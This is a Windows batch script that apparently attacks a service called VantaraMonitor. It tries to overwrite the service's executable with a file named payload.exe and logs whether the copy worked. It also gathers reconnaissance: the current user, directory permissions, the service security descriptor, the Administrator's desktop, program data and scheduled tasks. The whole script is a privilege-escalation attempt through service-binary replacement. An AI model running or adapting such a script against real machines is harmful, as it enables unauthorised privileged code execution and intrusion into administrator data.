@echo off
set O=C:\VantaraOps\diag2_out.txt
(echo === whoami === & whoami) > %O%
echo === MONITOR DIR === >> %O%
dir C:\ProgramData\Vantara\Monitor /a >> %O% 2>&1
echo === TASKLIST MONITOR === >> %O%
tasklist /fi "imagename eq VantaraMonitor.exe" >> %O% 2>&1
echo === TRY COPY OVER EXE === >> %O%
copy /y C:\VantaraOps\payload.exe C:\ProgramData\Vantara\Monitor\VantaraMonitor.exe >> %O% 2>&1
echo === COPY EXIT === >> %O%
echo %ERRORLEVEL% >> %O%
echo === SD === >> %O%
sc sdshow VantaraMonitor >> %O% 2>&1
echo === ADMIN DESKTOP === >> %O%
dir C:\Users\Administrator\Desktop /a >> %O% 2>&1
echo === VANTARA PROGRAMDATA === >> %O%
dir C:\ProgramData\Vantara /a /s >> %O% 2>&1
echo === SCHTASKS MONITOR === >> %O%
schtasks /query /fo list /v 2>nul | findstr /i "VantaraMonitor Vantara Monitor" >> %O% 2>&1
echo === DONE === >> %O%
